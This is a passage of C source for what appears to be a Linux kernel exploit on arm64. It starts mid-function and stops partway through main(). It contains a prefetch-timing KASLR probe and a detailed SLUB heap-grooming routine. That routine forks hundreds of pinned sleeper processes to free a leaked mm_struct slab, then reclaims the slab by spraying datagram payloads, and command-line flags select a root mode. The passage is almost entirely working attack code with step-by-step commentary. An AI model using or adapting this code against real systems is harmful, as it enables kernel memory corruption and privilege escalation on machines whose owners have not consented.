            while (p > 0 && ((low && top[p].sc < top[p - 1].sc) || (!low && top[p].sc > top[p - 1].sc))) {
                struct kp_ent t = top[p]; top[p] = top[p - 1]; top[p - 1] = t; p--;
            }
        }
    }
}

static uint32_t kp_addr_score(uint64_t a, int reps) {
    uint32_t s1 = kp_score(a, reps, 0);
    uint32_t s2 = kp_score(a, reps, 1);
    printf("[kp]   cal addr=%#llx prfm1=%u prfm8=%u\n", (unsigned long long)a, s1, s2);
    return s1;
}

static int run_kaslr_probe(void) {
    const uint64_t kbase = 0xffffff8008080000ULL;
    const uint64_t kstep = 0x200000ULL;
    const int KN = 65536;
    int reps = g_kp_reps, win = g_kp_win;
    if (reps < 4) reps = 4;
    if (reps > 64) reps = 64;
    if (win < 1) win = 1;
    if (win > 64) win = 64;
    uint64_t freq = 0;
#ifdef __aarch64__
    __asm__ volatile("mrs %0, cntfrq_el0" : "=r"(freq));
#endif
    printf("[kp] kaslr probe: base=%#llx step=%#llx n=%d reps=%d win=%d cntfrq=%llu\n",
           (unsigned long long)kbase, (unsigned long long)kstep, KN, reps, win,
           (unsigned long long)freq);
    fflush(stdout);
    uint32_t *s1 = malloc((size_t)KN * 4), *s2 = malloc((size_t)KN * 4);
    if (!s1 || !s2) { printf("[kp] malloc failed\n"); return 1; }
    uint64_t t0 = now_ms();
    uint64_t sum1 = 0, sum2 = 0;
    uint32_t mn1 = ~0u, mx1 = 0, mn2 = ~0u, mx2 = 0;
    for (int i = 0; i < KN; i++) {
        uint64_t a = kbase + (uint64_t)i * kstep;
        s1[i] = kp_score(a, reps, 0);
        s2[i] = kp_score(a, reps, 1);
        sum1 += s1[i]; sum2 += s2[i];
        if (s1[i] < mn1) mn1 = s1[i];
        if (s1[i] > mx1) mx1 = s1[i];
        if (s2[i] < mn2) mn2 = s2[i];
        if (s2[i] > mx2) mx2 = s2[i];
    }
    printf("[kp] scan done in %llums: prfm1 min=%u avg=%llu max=%u | prfm8 min=%u avg=%llu max=%u\n",
           (unsigned long long)(now_ms() - t0), mn1,
           (unsigned long long)(sum1 / (uint64_t)KN), mx1, mn2,
           (unsigned long long)(sum2 / (uint64_t)KN), mx2);
    fflush(stdout);

    const int TOPN = 20;
    struct kp_ent top[20];
    for (int mode = 0; mode < 2; mode++) {
        uint32_t *s = mode ? s2 : s1;
        for (int low = 1; low >= 0; low--) {
            int cnt = 0;
            for (int i = 0; i < KN; i++) kp_top_add(top, TOPN, &cnt, (uint32_t)i, s[i], low);
            printf("[kp] %s top%d %s:\n", mode ? "prfm8" : "prfm1", TOPN, low ? "LOW" : "HIGH");
            for (int j = 0; j < cnt; j++) {
                uint32_t idx = top[j].idx;
                printf("[kp]   #%02d k=%5u addr=%#llx score=%u\n", j + 1, idx,
                       (unsigned long long)(kbase + (uint64_t)idx * kstep), top[j].sc);
            }
            fflush(stdout);
        }
        /* best / worst contiguous windows (sum of `win` consecutive candidates) */
        uint64_t cur = 0;
        for (int i = 0; i < win; i++) cur += s[i];
        struct kp_ent wtop_low[12], wtop_high[12];
        int cl = 0, ch = 0;
        uint64_t best = cur, worst = cur;
        uint32_t bidx = 0, widx = 0;
        for (int i = 0; i + win <= KN; i++) {
            if (i > 0) cur += (uint64_t)s[i + win - 1] - s[i - 1];
            kp_top_add(wtop_low, 12, &cl, (uint32_t)i, (uint32_t)(cur / (uint64_t)win), 1);
            kp_top_add(wtop_high, 12, &ch, (uint32_t)i, (uint32_t)(cur / (uint64_t)win), 0);
            if (cur < best) { best = cur; bidx = (uint32_t)i; }
            if (cur > worst) { worst = cur; widx = (uint32_t)i; }
        }
        printf("[kp] %s window(%d) LOW-AVG candidates:\n", mode ? "prfm8" : "prfm1", win);
        for (int j = 0; j < cl; j++)
            printf("[kp]   #%02d k=%5u addr=%#llx avg=%u\n", j + 1, wtop_low[j].idx,
                   (unsigned long long)(kbase + (uint64_t)wtop_low[j].idx * kstep), wtop_low[j].sc);
        printf("[kp] %s window(%d) HIGH-AVG candidates:\n", mode ? "prfm8" : "prfm1", win);
        for (int j = 0; j < ch; j++)
            printf("[kp]   #%02d k=%5u addr=%#llx avg=%u\n", j + 1, wtop_high[j].idx,
                   (unsigned long long)(kbase + (uint64_t)wtop_high[j].idx * kstep), wtop_high[j].sc);
        fflush(stdout);
        (void)best; (void)worst; (void)bidx; (void)widx;
    }

    uint64_t local = 0;
    printf("[kp] calibration (same reps=%d):\n", reps);
    kp_addr_score((uint64_t)(uintptr_t)&local, reps);
    kp_addr_score(0x10000ULL, reps);
    kp_addr_score(kbase, reps);
    kp_addr_score(0xffffff8000000000ULL, reps);
    kp_addr_score(0xffffffc000000000ULL, reps);
    fflush(stdout);
    free(s1); free(s2);
    return 0;
}

static long meminfo_kb(const char *key) {
    FILE *f = fopen("/proc/meminfo", "r");
    if (!f) return -1;
    char line[160];
    long v = -1;
    size_t kl = strlen(key);
    while (fgets(line, sizeof line, f)) {
        if (!strncmp(line, key, kl) && line[kl] == ':') {
            if (sscanf(line + kl + 1, "%ld", &v) != 1) v = -1;
            break;
        }
    }
    fclose(f);
    return v;
}

static void memdbg(const char *tag) {
    if (!g_mem_dbg) return;
    printf("[rc] mem %s MemFree=%ld Slab=%ld SReclaim=%ld SUnreclaim=%ld t=%llums\n",
           tag, meminfo_kb("MemFree"), meminfo_kb("Slab"),
           meminfo_kb("SReclaimable"), meminfo_kb("SUnreclaim"),
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
}


/* ---- frozen-S reclaim (SLUB cpu_partial -> unfreeze_partials discard) ----
 *  1. Fork 36 fillers before + 36 after the leak child: any slab the leak
 *     lands in is 100% ours (36 consecutive allocations cover a slab
 *     regardless of SLAB_FREELIST_RANDOM slot order / slab offset).
 *  2. Leak succeeds -> fork ballast on the parent CPU while the leak child
 *     is parked at the gate and S is still full (ballast cannot enter S):
 *       b3: 576 children (pinned parent CPU) for 14 seed slabs,
 *       b0: 936 children (pinned another CPU) for 24 preload slabs.
 *  3. Release the gate: the leak child is single-threaded (ks_worker joins
 *     its thread pile), so exit_mm() frees its mm on the parent CPU ->
 *     S full->35 => frozen on the parent CPU's cpu_partial.
 *  4. Kill the 72 pre/post fillers: they are pinned to OTHER CPUs, so S's
 *     remaining 35 objects are freed cross-CPU into the frozen slab
 *     (was_frozen path, no list ops) -> S empty & still frozen on parent
 *     CPU.  Other slabs freeze on the other CPUs' cpu_partial lists.
 *  5. Preload node partial count: kill 24 b0 seed children (one per distinct
 *     full slab, spaced MM_OBJS apart) on another CPU.  Each first-free
 *     freezes its slab (pobjects +1); put_cpu_partial drains whenever old
 *     pobjects > 13, and a drain leaves at most 14 pages on the CPU list,
 *     so at least 24-14 = 10 partial (inuse 35) slabs are added to the
 *     node partial list => nr_partial >= 10 globally.  This makes the S
 *     discard independent of any stale cpu_partial pobjects / ordering.
 *  6. Kill 14 b3 seed children on the parent CPU: each first-free freezes
 *     its slab on the parent CPU, and once 14 pages accumulate the drain
 *     runs.  S (inuse 0) is processed by unfreeze_partials() with
 *     nr_partial already >= 10 -> discard_slab -> buddy.
 *  7. Immediately burst dgrams on the parent CPU to claim S as kmalloc-4096.
 * ------------------------------------------------------------------------- */
#define FS_FILL_N   36
#define FS_BALL3    576     /* 16 slabs, pinned parent CPU */
#define FS_BALL0    936     /* 26 slabs, pinned preload CPU */
#define FS_SEEDS    14
#define FS_PRELOAD  24

static int run_frozen_s(struct ks_out *o, uint64_t *out_S) {
    int avail[16], na = get_online_cpus(avail, 16);
    int oth[8], no = 0;
    for (int i = 0; i < na; i++)
        if (avail[i] != g_parent_cpu && no < 8) oth[no++] = avail[i];
    if (!no) oth[no++] = g_parent_cpu;
    int pre_cpu = oth[0];
    printf("[rc] fs: parent_cpu=%d preload_cpu=%d fill=%d b3=%d b0=%d seeds=%d preload=%d other_cpus=",
           g_parent_cpu, pre_cpu, FS_FILL_N, FS_BALL3, FS_BALL0, FS_SEEDS, FS_PRELOAD);
    for (int i = 0; i < no; i++) printf("%s%d", i ? "," : "", oth[i]);
    printf(" t=%llums\n", (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);

    volatile int *kgate = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                              MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (kgate == MAP_FAILED) kgate = NULL;
    pid_t pre[FS_FILL_N], post[FS_FILL_N], leak = -1;
    int npre = 0, npost = 0;
    uint64_t mm = 0;
    for (int attempt = 0; attempt < 4; attempt++) {
        memset(o, 0, 4096);
        if (kgate) kgate[0] = kgate[1] = 0;
        npre = npost = 0; leak = -1;
        for (int i = 0; i < FS_FILL_N; i++) {
            pid_t p = fork_sleeper_cpu(oth[i % no]);
            if (p <= 0) { printf("[rc] fs fork pre fail i=%d errno=%d\n", i, errno); break; }
            pre[npre++] = p;
        }
        leak = fork();
        if (leak == 0) {
            ks_worker(o);
            pin_cpu(g_parent_cpu);
            if (kgate) {
                kgate[0] = 1;
                while (!kgate[1]) usleep(1000);
            }
            _exit(0);
        }
        if (leak <= 0) { printf("[rc] fs fork leak fail errno=%d\n", errno); leak = -1; break; }
        for (int i = 0; i < FS_FILL_N; i++) {
            pid_t p = fork_sleeper_cpu(oth[i % no]);
            if (p <= 0) { printf("[rc] fs fork post fail i=%d errno=%d\n", i, errno); break; }
            post[npost++] = p;
        }
        printf("[rc] fs attempt=%d pre=%d post=%d t=%llums\n", attempt, npre, npost,
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
        int lw = 0;
        while (!o->done && lw++ < 180000) usleep(1000);
        int gw = 0;
        while (kgate && !kgate[0] && gw++ < 20000) usleep(1000);
        if (o->done && o->mm && o->model_ok == 1 && kgate && kgate[0]) {
            mm = o->mm;
            break;
        }
        printf("[rc] fs attempt %d rejected (done=%d model_ok=%d ncons=%d gate=%d) -> retry\n",
               attempt, o->done, o->model_ok, o->ncons, kgate ? kgate[0] : -1);
        fflush(stdout);
        if (kgate) kgate[1] = 1;
        if (leak > 0) { waitpid_spin(leak); leak = -1; }
        kill_reap_all(pre, npre);
        kill_reap_all(post, npost);
        npre = npost = 0;
    }
    if (!mm || leak <= 0 || !kgate) {
        printf("[rc] fs leak failed -> abort\n");
        if (kgate) kgate[1] = 1;
        if (leak > 0) waitpid_spin(leak);
        kill_reap_all(pre, npre);
        kill_reap_all(post, npost);
        return 1;
    }
    uint64_t S = mm & ~(SLAB_BYTES - 1);
    uint64_t mm_off = mm & (SLAB_BYTES - 1);
    printf("[rc] leak done mm=%#llx page_base=%#llx ncons=%d model_ok=%d t=%llums\n",
           (unsigned long long)mm, (unsigned long long)S, o->ncons, o->model_ok,
           (unsigned long long)(now_ms() - g_t0));
    printf("[rc] S=%#llx mm_off=%#llx (obj #%llu of %d, stride %#llx)\n",
           (unsigned long long)S, (unsigned long long)mm_off,
           (unsigned long long)(mm_off / MM_STRIDE), (int)MM_OBJS,
           (unsigned long long)MM_STRIDE);
    fflush(stdout);

    pid_t *bp0 = calloc(FS_BALL0, sizeof(pid_t));
    pid_t *bp3 = calloc(FS_BALL3, sizeof(pid_t));
    int bn0 = 0, bn3 = 0;
    if (bp3) {
        for (int i = 0; i < FS_BALL3; i++) {
            pid_t p = fork_sleeper();
            if (p <= 0) break;
            bp3[bn3++] = p;
        }
    }
    if (bp0) {
        for (int i = 0; i < FS_BALL0; i++) {
            pid_t p = fork_sleeper_cpu(pre_cpu);
            if (p <= 0) break;
            bp0[bn0++] = p;
        }
    }
    int need3 = 72 + (int)MM_OBJS * (FS_SEEDS - 1) + 1;
    int need0 = 72 + (int)MM_OBJS * (FS_PRELOAD - 1) + 1;
    printf("[rc] fs ballast b3=%d(need>=%d) b0=%d(need>=%d) t=%llums\n",
           bn3, need3, bn0, need0, (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    if (bn3 < need3 || bn0 < need0) {
        printf("[rc] fs ballast too few -> abort\n");
        if (kgate) kgate[1] = 1;
        waitpid_spin(leak);
        kill_reap_all(pre, npre);
        kill_reap_all(post, npost);
        kill_reap_all(bp3, bn3);
        kill_reap_all(bp0, bn0);
        return 1;
    }

    /* sockets + payload + prefill BEFORE S is freed */
    for (int i = 0; i < g_burst_socks; i++) {
        if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, g_bv[i]) < 0) {
            printf("[rc] burst socketpair %d failed errno=%d\n", i, errno);
            g_burst_socks = i; break;
        }
        int bufsz = 8 << 20;
        setsockopt(g_bv[i][0], SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof bufsz);
        setsockopt(g_bv[i][1], SOL_SOCKET, SO_RCVBUF, &bufsz, sizeof bufsz);
    }
    for (int i = 0; i < g_spray_socks; i++) {
        if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, g_sv[i]) < 0) {
            printf("[rc] spray socketpair %d failed errno=%d\n", i, errno);
            g_spray_socks = i; break;
        }
        int bufsz = 8 << 20;
        setsockopt(g_sv[i][0], SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof bufsz);
        setsockopt(g_sv[i][1], SOL_SOCKET, SO_RCVBUF, &bufsz, sizeof bufsz);
    }
    uint8_t *payload = malloc(SPRAY_LEN);
    if (!payload) return 1;
    build_payload(payload, S);
    printf("[rc] sockets ready burst=%d spray=%d t=%llums\n",
           g_burst_socks, g_spray_socks, (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    int pre1 = 0, pre2 = 0;
    int want = g_prefill + g_topup;
    if (g_do_spray && want > 0) {
        for (int i = 0; i < g_spray_socks && (pre1 + pre2) < want; i++) {
            for (int k = 0; k < 4096 && (pre1 + pre2) < want; k++) {
                *(uint32_t *)(payload + RC_IDX_OFF) = (uint32_t)(pre1 + pre2);
                if (send(g_sv[i][0], payload, SPRAY_LEN, MSG_DONTWAIT) != (ssize_t)SPRAY_LEN)
                    break;
                if (pre1 < g_prefill) pre1++; else pre2++;
            }
        }
        printf("[rc] prefill sent=%d+%d t=%llums\n", pre1, pre2,
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
    }

    uint64_t tcrit = now_ms();
    kgate[1] = 1;
    waitpid_spin(leak);
    leak = -1;
    printf("[rc] fs leak reaped (S frozen on cpu%d) t=%llums\n", g_parent_cpu,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);

    for (int i = 0; i < npre; i++) kill(pre[i], SIGKILL);
    for (int i = 0; i < npost; i++) kill(post[i], SIGKILL);
    for (int i = 0; i < npre; i++) waitpid_spin(pre[i]);
    for (int i = 0; i < npost; i++) waitpid_spin(post[i]);
    printf("[rc] fs window freed=%d t=%llums (%llums since leak)\n", npre + npost,
           (unsigned long long)(now_ms() - g_t0),
           (unsigned long long)(now_ms() - tcrit));
    fflush(stdout);

    /* preload node partial on another CPU: >= FS_PRELOAD-14=10 partial slabs */
    int pd = 0;
    for (int k = 0; k < FS_PRELOAD; k++) {
        int idx = 72 + (int)MM_OBJS * k;
        if (idx >= bn0) break;
        pid_t p = bp0[idx];
        if (p <= 0) continue;
        kill(p, SIGKILL);
        waitpid_spin(p);
        bp0[idx] = -1;
        pd++;
    }
    printf("[rc] fs preload=%d (cpu%d node partial) t=%llums (%llums since leak)\n",
           pd, pre_cpu, (unsigned long long)(now_ms() - g_t0),
           (unsigned long long)(now_ms() - tcrit));
    fflush(stdout);

    int sd = 0;
    for (int k = 0; k < FS_SEEDS; k++) {
        int idx = 72 + (int)MM_OBJS * k;
        if (idx >= bn3) break;
        pid_t p = bp3[idx];
        if (p <= 0) continue;
        kill(p, SIGKILL);
        waitpid_spin(p);
        bp3[idx] = -1;
        sd++;
    }
    printf("[rc] fs seeds=%d (drain+discard S) t=%llums (%llums since leak)\n", sd,
           (unsigned long long)(now_ms() - g_t0),
           (unsigned long long)(now_ms() - tcrit));
    fflush(stdout);

    uint64_t ts = now_ms();
    g_burst_sent = 0;
    int base_idx = pre1 + pre2;
    if (g_max_dgrams < 1) g_max_dgrams = 1;
    for (int i = 0; i < g_burst_socks && g_burst_sent < g_max_dgrams; i++) {
        *(uint32_t *)(payload + RC_IDX_OFF) = (uint32_t)(base_idx + g_burst_sent);
        if (send(g_bv[i][0], payload, SPRAY_LEN, MSG_DONTWAIT) == (ssize_t)SPRAY_LEN)
            g_burst_sent++;
    }
    printf("[rc] burst sent=%d (prefill %d+%d) total=%d t=%llums in %llums\n",
           g_burst_sent, pre1, pre2, base_idx + g_burst_sent,
           (unsigned long long)(now_ms() - g_t0),
           (unsigned long long)(now_ms() - ts));
    fflush(stdout);
    memdbg("burst");
    *out_S = S;

    uint64_t tc = now_ms();
    kill_reap_all(bp3, bn3);
    kill_reap_all(bp0, bn0);
    free(bp3);
    free(bp0);
    printf("[rc] fs ballast cleanup done t=%llums (%llums)\n",
           (unsigned long long)(now_ms() - g_t0),
           (unsigned long long)(now_ms() - tc));
    fflush(stdout);
    free(payload);
    return 0;
}

int main(int argc, char **argv) {
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--pre-slabs") && i + 1 < argc) g_pre_slabs = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--post-slabs") && i + 1 < argc) g_post_slabs = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--burst-socks") && i + 1 < argc) g_burst_socks = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--spray-socks") && i + 1 < argc) g_spray_socks = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--probe")) g_do_probe = 1;
        else if (!strcmp(argv[i], "--no-spray")) g_do_spray = 0;
        else if (!strcmp(argv[i], "--threads") && i + 1 < argc) g_threads = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--scan") && i + 1 < argc) g_scan = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--repeats") && i + 1 < argc) g_repeats = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--brute-threads") && i + 1 < argc) g_brute_threads = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--leak-cpu") && i + 1 < argc) { g_cpu = atoi(argv[++i]); g_leak_cpu_set = 1; }
        else if (!strcmp(argv[i], "--parent-cpu") && i + 1 < argc) g_parent_cpu = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--max-dgrams") && i + 1 < argc) g_max_dgrams = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--probe-warm") && i + 1 < argc) g_probe_warm = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--sweep")) g_sweep = 1;
        else if (!strcmp(argv[i], "--sweep-rounds") && i + 1 < argc) g_sweep_rounds = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--sweep-step") && i + 1 < argc) g_sweep_step = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--sweep-jump") && i + 1 < argc) g_sweep_jump = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--oracle-threads") && i + 1 < argc) g_oracle_threads = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--oracle-selftest")) g_oracle_selftest = 1;
        else if (!strcmp(argv[i], "--helper-only")) g_helper_only = 1;
        else if (!strcmp(argv[i], "--batch") && i + 1 < argc) g_batch = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--batch-step") && i + 1 < argc) g_batch_step = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--batch-spread")) g_batch_spread = 1;
        else if (!strcmp(argv[i], "--peek")) g_do_peek = 1;
        else if (!strcmp(argv[i], "--drain-recheck")) g_drain_recheck = 1;
        else if (!strcmp(argv[i], "--marker")) g_marker = 1;
        else if (!strcmp(argv[i], "--oracle")) g_oracle = 1;
        else if (!strcmp(argv[i], "--root")) g_root_mode = 1;
        else if (!strcmp(argv[i], "--root-leak")) { g_root_mode = 1; g_root_leak = 1; }
        else if (!strcmp(argv[i], "--oracle-mode") && i + 1 < argc) g_oracle_mode = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--trig-delay") && i + 1 < argc) g_trig_delay_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--waiter-cpu") && i + 1 < argc) g_s3_waiter_cpu = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--drain-loops") && i + 1 < argc) g_s3_drain_loops = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--prefill") && i + 1 < argc) g_prefill = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--topup") && i + 1 < argc) g_topup = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--verify")) g_verify_s = 1;
        else if (!strcmp(argv[i], "--keep-partial")) g_keep_partial = 1;
        else if (!strcmp(argv[i], "--batch-posts")) { g_keep_partial = 1; g_batch_posts = 1; }
        else if (!strcmp(argv[i], "--mem-dbg")) g_mem_dbg = 1;
        else if (!strcmp(argv[i], "--frozen-s")) g_frozen_s = 1;
        else if (!strcmp(argv[i], "--hold")) g_hold = 1;
        else if (!strcmp(argv[i], "--kaslr-probe")) g_kaslr_probe = 1;
        else if (!strcmp(argv[i], "--kp-reps") && i + 1 < argc) g_kp_reps = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--kp-win") && i + 1 < argc) g_kp_win = atoi(argv[++i]);
        else {
            printf("usage: %s [--pre-slabs N] [--post-slabs N] [--burst-socks N]"
                   " [--spray-socks N] [--probe] [--no-spray] [--threads N]"
                   " [--scan N] [--repeats N] [--leak-cpu N] [--parent-cpu N]"
                   " [--prefill N] [--topup N] [--marker] [--oracle] [--hold]\n", argv[0]);
            return 2;
        }
    }
    if (!g_leak_cpu_set) g_cpu = g_parent_cpu;
    if (g_burst_socks < 0 || g_burst_socks > RC_MAX_SOCKS) g_burst_socks = 256;
    if (g_spray_socks < 0 || g_spray_socks > RC_MAX_SOCKS) g_spray_socks = 64;
    if (g_pre_slabs < 1) g_pre_slabs = 16;
    if (g_post_slabs < 1) g_post_slabs = 3;

    struct rlimit rl;
    if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
        rl.rlim_cur = rl.rlim_max;
        setrlimit(RLIMIT_NOFILE, &rl);
    }
    pin_cpu(g_parent_cpu);
    if (g_kaslr_probe) return run_kaslr_probe();
    uint64_t t0 = now_ms();
    g_t0 = t0;
    printf("[rc] x27 reclaim: pre=%d slabs post=%d slabs burst=%d spray=%d probe=%d parent_cpu=%d leak_cpu=%d\n",
           g_pre_slabs, g_post_slabs, g_burst_socks, g_spray_socks, g_do_probe,
           g_parent_cpu, g_cpu);
    fflush(stdout);

    struct ks_out *o = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                            MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (o == MAP_FAILED) { printf("[rc] mmap out failed\n"); return 1; }
    memset(o, 0, 4096);

    /* ---- 0. helper process: leaks its own mm, serves oracle queries --- */
    if (g_sweep || g_batch > 0) {
        g_h = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                   MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (g_h == MAP_FAILED) { printf("[rc] hshm mmap failed\n"); return 1; }
        memset(g_h, 0, 4096);
        g_h->selftest = g_oracle_selftest;
        printf("[rc] starting oracle helper (leak own mm%s) ...\n",
               g_oracle_selftest ? " + selftest" : "");
        fflush(stdout);
        pid_t hp = fork();
        if (hp == 0) { helper_main(g_h); _exit(0); }
        int hw = 0;
        while (!__atomic_load_n(&g_h->ready, __ATOMIC_ACQUIRE) && hw++ < 120000)
            usleep(1000);
        printf("[rc] helper mm=%#llx model_ok=%d ready=%d t=%llums\n",
               (unsigned long long)g_h->mm, g_h->model_ok,
               __atomic_load_n(&g_h->ready, __ATOMIC_ACQUIRE),
               (unsigned long long)(now_ms() - t0));
        if (g_oracle_selftest)
            printf("[rc] selftest hit=%d j=%d (expect hit=1 j=%llu) made=%d fast=%llu self1=%llu self2=%llu max1=%llu max2=%llu\n",
                   g_h->st_hit, g_h->st_j,
                   (unsigned long long)((g_h->mm & (SLAB_BYTES - 1)) / MM_STRIDE),
                   g_h->st_made,
                   (unsigned long long)g_h->st_fast,
                   (unsigned long long)g_h->st_self1,
                   (unsigned long long)g_h->st_self2,
                   (unsigned long long)g_h->st_max1,
                   (unsigned long long)g_h->st_max2);
        if (g_oracle_selftest)
            printf("[rc] selftest dbg tj=%d eq1=%llu eq2=%llu d1=%llu d2=%llu da1off=%d\n",
                   g_h->st_j1, (unsigned long long)g_h->st_dbg3,
                   (unsigned long long)g_h->st_dbg4,
                   (unsigned long long)g_h->st_dbg1,
                   (unsigned long long)g_h->st_dbg2, g_h->st_j2);
        fflush(stdout);
        if (g_helper_only) { printf("[rc] helper-only -> exit\n"); return 0; }
        if (!g_h->mm || g_h->model_ok != 1 ||
            !__atomic_load_n(&g_h->ready, __ATOMIC_ACQUIRE)) {
            printf("[rc] helper leak failed -> abort\n");
            return 1;
        }
    }

    uint64_t S = 0;
    if (g_frozen_s) {
        int frc = run_frozen_s(o, &S);
        if (frc) { printf("[rc] frozen-s reclaim failed rc=%d\n", frc); return frc; }
        if (g_do_peek) peek_scan(S);
        goto after_burst;
    }

    /* ---- 1. pre sleepers (fill whole order-3 mm slabs) ---------------- */
    pid_t pids[RC_MAX_PIDS];
    int npids = 0;
    int pre_n = g_pre_slabs * (int)MM_OBJS;
    int post_n = g_post_slabs * (int)MM_OBJS;
    for (int i = 0; i < pre_n && npids < RC_MAX_PIDS; i++) {
        pid_t p = fork_sleeper();
        if (p <= 0) { printf("[rc] fork pre failed at %d errno=%d\n", i, errno); break; }
        pids[npids++] = p;
    }
    printf("[rc] pre sleepers=%d t=%llums\n", npids, (unsigned long long)(now_ms() - t0));
    fflush(stdout);

    /* ---- 2+3+4. leak child + post sleepers, retry on rejection ------- */
    int post_start = npids;
    uint64_t mm = 0;
    volatile int *kgate = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                              MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (kgate == MAP_FAILED) kgate = NULL;
    for (int attempt = 0; attempt < 3; attempt++) {
        memset(o, 0, 4096);
        if (kgate) kgate[0] = kgate[1] = 0;
        pid_t leak = fork();
        if (leak == 0) {
            ks_worker(o);
            /* Hold our mm (and S slab full) until the parent has forked the
             * ballast sleepers, so ballast can never land in S slab. */
            pin_cpu(g_parent_cpu);
            if (kgate) {
                kgate[0] = 1;
                while (!kgate[1]) usleep(1000); /* pause() would never see the write */
            }
            _exit(0);
        }
        if (leak <= 0) { printf("[rc] fork leak failed errno=%d\n", errno); break; }
        /* post sleepers: fill the leak child's slab */
        int before = npids;
        for (int i = 0; i < post_n && npids < RC_MAX_PIDS; i++) {
            pid_t p = fork_sleeper();
            if (p <= 0) { printf("[rc] fork post failed at %d errno=%d\n", i, errno); break; }
            pids[npids++] = p;
        }
        printf("[rc] attempt=%d post sleepers=%d total=%d t=%llums\n", attempt,
               npids - before, npids, (unsigned long long)(now_ms() - t0));
        fflush(stdout);
        int lw = 0;
        while (!o->done && lw++ < 180000) usleep(1000);
        /* Wait until the leak child is parked at the gate (mm still allocated,
         * S slab still full), then fork ballast thoroughly clear of S. */
        for (int gw = 0; kgate && gw < 3000 && !kgate[0]; gw++) usleep(1000);
        if (g_keep_partial && !g_bpids && o->done && o->mm && o->model_ok == 1) {
            int bn_max = (int)MM_OBJS * 16;
            g_bpids = calloc((size_t)bn_max, sizeof(pid_t));
            if (g_bpids) {
                for (int i = 0; i < bn_max; i++) {
                    pid_t p = fork_sleeper();
                    if (p <= 0) break;
                    g_bpids[g_bn++] = p;
                }
                printf("[rc] ballast sleepers=%d t=%llums\n", g_bn,
                       (unsigned long long)(now_ms() - t0));
                fflush(stdout);
            }
        }
        if (kgate) kgate[1] = 1;
        waitpid(leak, NULL, 0);
        if (o->done && o->mm && o->model_ok == 1) { mm = o->mm; break; }
        printf("[rc] leak attempt %d rejected (done=%d model_ok=%d ncons=%d) -> retry\n",
               attempt, o->done, o->model_ok, o->ncons);
        fflush(stdout);
    }
    printf("[rc] leak done mm=%#llx page_base=%#llx ncons=%d model_ok=%d t=%llums\n",
           (unsigned long long)mm,
           (unsigned long long)(mm & ~(SLAB_BYTES - 1)), o->ncons, o->model_ok,
           (unsigned long long)(now_ms() - t0));
    if (!mm || o->model_ok != 1) {
        printf("[rc] leak failed/rejected -> abort\n");
        kill_reap_all(pids, npids);
        return 1;
    }
    S = mm & ~(SLAB_BYTES - 1);
    uint64_t mm_off = mm & (SLAB_BYTES - 1);
    printf("[rc] S=%#llx mm_off=%#llx (obj #%llu of %d, stride %#llx)\n",
           (unsigned long long)S, (unsigned long long)mm_off,
           (unsigned long long)(mm_off / MM_STRIDE), (int)MM_OBJS,
           (unsigned long long)MM_STRIDE);

    /* ---- 5. sockets BEFORE freeing (socket allocs can't steal S) ------ */
    for (int i = 0; i < g_burst_socks; i++) {
        if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, g_bv[i]) < 0) {
            printf("[rc] burst socketpair %d failed errno=%d\n", i, errno);
            g_burst_socks = i; break;
        }
        int bufsz = 8 << 20;
        setsockopt(g_bv[i][0], SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof bufsz);
        setsockopt(g_bv[i][1], SOL_SOCKET, SO_RCVBUF, &bufsz, sizeof bufsz);
    }
    for (int i = 0; i < g_spray_socks; i++) {
        if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, g_sv[i]) < 0) {
            printf("[rc] spray socketpair %d failed errno=%d\n", i, errno);
            g_spray_socks = i; break;
        }
        int bufsz = 8 << 20;
        setsockopt(g_sv[i][0], SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof bufsz);
        setsockopt(g_sv[i][1], SOL_SOCKET, SO_RCVBUF, &bufsz, sizeof bufsz);
    }
    uint8_t *payload = malloc(SPRAY_LEN);
    if (!payload) { kill_reap_all(pids, npids); return 1; }
    build_payload(payload, S);
